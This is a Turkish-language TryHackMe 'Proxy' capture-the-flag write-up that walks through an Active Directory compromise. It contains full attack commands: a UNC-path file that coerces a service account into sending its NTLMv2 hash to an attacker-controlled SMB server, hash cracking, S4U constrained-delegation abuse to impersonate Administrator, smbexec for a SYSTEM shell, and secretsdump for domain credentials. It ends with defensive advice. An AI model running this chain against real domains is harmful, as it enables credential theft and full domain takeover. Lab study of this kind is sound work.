Bu writeup, TryHackMe'nin **Proxy** odasını baştan sona çözüyor. Oda güzel bir AD zinciri sunuyor: anonim SMB erişiminden başlayıp, otomatik dosya işleyen bir servis hesabını **coercion** ile kimlik doğrulamaya zorlayıp NTLMv2 hash'ini çalıyor, kırıyor ve BloodHound'un gösterdiği **constrained delegation** yolunu S4U ile sömürerek Administrator biletiyle domain'i devralıyoruz.

> Not: Bu yazı [0xb0b'un writeup'ından](https://0xb0b.gitbook.io/writeups/tryhackme/2026/proxy) yararlanılarak hazırlanmıştır. Parola ve flag değerlerini sansürledim. Teknikler yalnızca izinli ortamlarda denenmelidir.

Bu yazı [AD serisinin](post.html?p=tryhackme-active-directory-basics) devamı niteliğinde — [breaching](post.html?p=tryhackme-intro-to-ad-breaching) ve [credential harvesting](post.html?p=tryhackme-credential-harvesting) kavramlarını burada iş başında görüyoruz.

## Hedef

| | |
|---|---|
| Platform | TryHackMe |
| Oda | Proxy |
| Hedef | DC01.ctf.local (Windows Server 2019 DC) |
| Zincir | Anonim SMB → Coercion → Constrained Delegation → Domain Compromise |

## 1. Keşif

Hızlı bir port taramasıyla başlıyoruz:

```bash
rustscan -b 500 -a <HEDEF_IP> --top -- -sC -sV -Pn
```

Klasik bir domain controller tablosu çıkıyor: DNS (53), Kerberos (88/464), LDAP (389/636/3268/3269), SMB (139/445, **signing zorunlu**), RDP (3389), AD Web Services (9389). SMB signing zorunlu olduğu için relay saldırısı masada yok — hash'i **kırmamız** gerekecek.

Önce `/etc/hosts`'u düzenleyelim (Kerberos FQDN'e duyarlı):

```bash
nxc smb <HEDEF_IP> -u 'guest' -p '' --generate-hosts-file hosts
# 10.x.x.x  DC01.ctf.local ctf.local DC01
```

## 2. Anonim SMB keşfi

Guest/anonim erişimi deneyelim:

```bash
nxc smb <HEDEF_IP> -u 'guest' -p '' --shares
```

Yazılabilir bir **`IT-Shared`** paylaşımı guest'e açık — bu zincirin kapısı. Kullanıcıları da RID cycling ile toplayalım:

```bash
nxc smb <HEDEF_IP> -u 'guest' -p '' --rid
```

Çıkan hesaplar arasında `svc.scanner`, `svc.mssql`, `helpdesk.bob`, `it.admin` var. "scanner" adındaki bir servis hesabı her zaman ilgi çekicidir.

## 3. Paylaşımı inceleme

```bash
smbclient.py guest:''@DC01.ctf.local
use IT-Shared
mget *
```

İndirdiğimiz dosyalardan **`IT-Onboarding-Checklist.txt`** kritik bilgi veriyor: `svc.scanner`, paylaşıma konan dosyaları **her 2 dakikada bir** işliyor — metadata ve ikon çıkarımı yapıyor. İşte bu, dosya tabanlı **coercion** için mükemmel bir zemin: ikonu çizmeye çalışırken bizim sunucumuza kimlik doğrulayacak.

(Paylaşımda bir de credential yedeği vardı ama o kimlik bilgileri tutmadı — tuzak ya da eski.)

## 4. Coercion ile NTLMv2 hash yakalama

Mantık şu: `svc.scanner` dosyaları işlerken, içinde bize bir **UNC yolu** barındıran bir dosya koyarsak, o yola bağlanmaya çalışırken NTLMv2 hash'ini bize gönderir.

Önce kendi SMB sunucumuzu açıyoruz:

```bash
smbserver.py -smb2support SHARE $(pwd)
```

Sonra servis hesabının işleyeceği, bizim IP'mize UNC yolu içeren bir dosya hazırlayıp paylaşıma koyuyoruz:

```powershell
# test.ps1
Test-Path \\<SALDIRGAN_IP>\icons\icon.ico
```

```bash
smbclient.py guest:''@DC01.ctf.local
use IT-Shared
put test.ps1
```

İki dakika içinde `svc.scanner` dosyayı işliyor, UNC yoluna bağlanmaya çalışıyor ve SMB sunucumuzda NTLMv2 hash'i düşüyor.

> `icon.ico`'nun gerçekten var olması gerekmez — Windows **bağlanmaya çalışırken** zaten kimlik doğruluyor. Hash'i düşüren şey bağlantının kurulması değil, denenmesi.

## 5. Hash'i kırma

SMB signing zorunlu olduğu için relay yapamıyoruz; hash'i çevrimdışı kırıyoruz:

```bash
hashcat -a0 -m5600 hash.txt /usr/share/wordlists/rockyou.txt
```

- `-m 5600` → NetNTLMv2 modu

rockyou ile `svc.scanner`'ın parolası çıkıyor. Doğrulayalım:

```bash
nxc smb DC01.ctf.local -u 'svc.scanner' -p '<REDACTED>' --shares
```

## 6. BloodHound ile saldırı yolunu bulma

Elimizde geçerli bir domain hesabı var; artık domain'i tarayabiliriz:

```bash
bloodhound-ce.py --zip -c All -d ctf.local -u 'svc.scanner' -p '<REDACTED>' -dc DC01.ctf.local -ns <HEDEF_IP>
```

Kritik bulgu: **`svc.scanner`, DC01 üzerinde constrained delegation hakkına sahip** (`AllowedToDelegate`), üstelik `cifs` servisi için ve **protocol transition** açık. Bu, `svc.scanner`'ın **herhangi bir kullanıcı adına** DC01'in CIFS servisine bilet alabilmesi demek — yani Administrator'ı taklit edebiliriz.

## 7. Constrained Delegation istismarı (S4U2Self + S4U2Proxy)

Saldırının kalbi. Önce Kerberos için hazırlık (saat senkronu + hosts) yapılmış olmalı. Sonra `svc.scanner` kimliğiyle Administrator adına CIFS bileti üretiyoruz:

```bash
getST.py ctf.local/svc.scanner:'<REDACTED>' \
  -spn cifs/DC01.ctf.local \
  -impersonate Administrator \
  -dc-ip <HEDEF_IP>
```

İçeride iki Kerberos adımı dönüyor:

- **S4U2Self:** `svc.scanner`, "Administrator adına kendime bilet ver" der → DC verir (delegation hakkı var).
- **S4U2Proxy:** o bileti "`cifs/DC01` servisine genişlet" → DC, SPN izinliyse onaylar.

Çıktı: `Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache`

> Constrained delegation'ın tasarımsal zayıflığı: S4U2Proxy'de servis adını (örn. `http/DC01` yerine `cifs/DC01`) serbestçe değiştirebilirsin (`-altservice`). "Bir servise izin" pratikte "o makinedeki her servise izin"e dönüşür. Burada SPN zaten `cifs` olduğu için gerek kalmadı.

## 8. Bileti kullanıp domain'i devralma

Bileti ortam değişkenine koyup Kerberos ile kimlik doğruluyoruz:

```bash
export KRB5CCNAME=Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache

smbexec.py -k -no-pass ctf.local/Administrator@DC01.ctf.local
```

- `-k` → Kerberos kimlik doğrulama
- `-no-pass` → parola sorma, `KRB5CCNAME`'deki bileti kullan

DC üzerinde SYSTEM kabuğu elimizde. Flag, Administrator'ın masaüstünde. Son olarak tüm domain hash'lerini çekiyoruz:

```bash
secretsdump.py -k -no-pass ctf.local/Administrator@DC01.ctf.local
```

## Özet

Zincir netti: **anonim SMB → yazılabilir paylaşım → coercion ile servis hesabı hash'i → kırma → BloodHound → constrained delegation (S4U) → DC'de SYSTEM.** Tek bir exploit yok; her adım bir yanlış yapılandırma.

## Savunma tarafı

- **Anonim/guest SMB'yi kapat** ve paylaşım izinlerinde en az yetki uygula; guest'e yazılabilir paylaşım felakettir.
- **Otomatik dosya işleyen servisleri izole et** — metadata/ikon çıkarımı UNC yollarını takip etmemeli; giden SMB (445) dışarı çıkamamalı.
- **Servis hesaplarına güçlü parola** (gMSA) ver; `svc.scanner` zayıf parola yüzünden kırıldı.
- **Constrained delegation'ı sınırla:** protocol transition'ı (`TrustedToAuthForDelegation`) gerçekten gerekmedikçe açma; hassas hesapları "Account is sensitive and cannot be delegated" olarak işaretle.
- **SMB signing zaten zorunluydu** — bu relay'i engelledi; her yerde açık olmalı.

Bir sonraki delegation yazısında aynı sonuca farklı bir yoldan — **RBCD** ile — ulaşan [Forward odasını](post.html?p=tryhackme-forward) ele alıyorum.
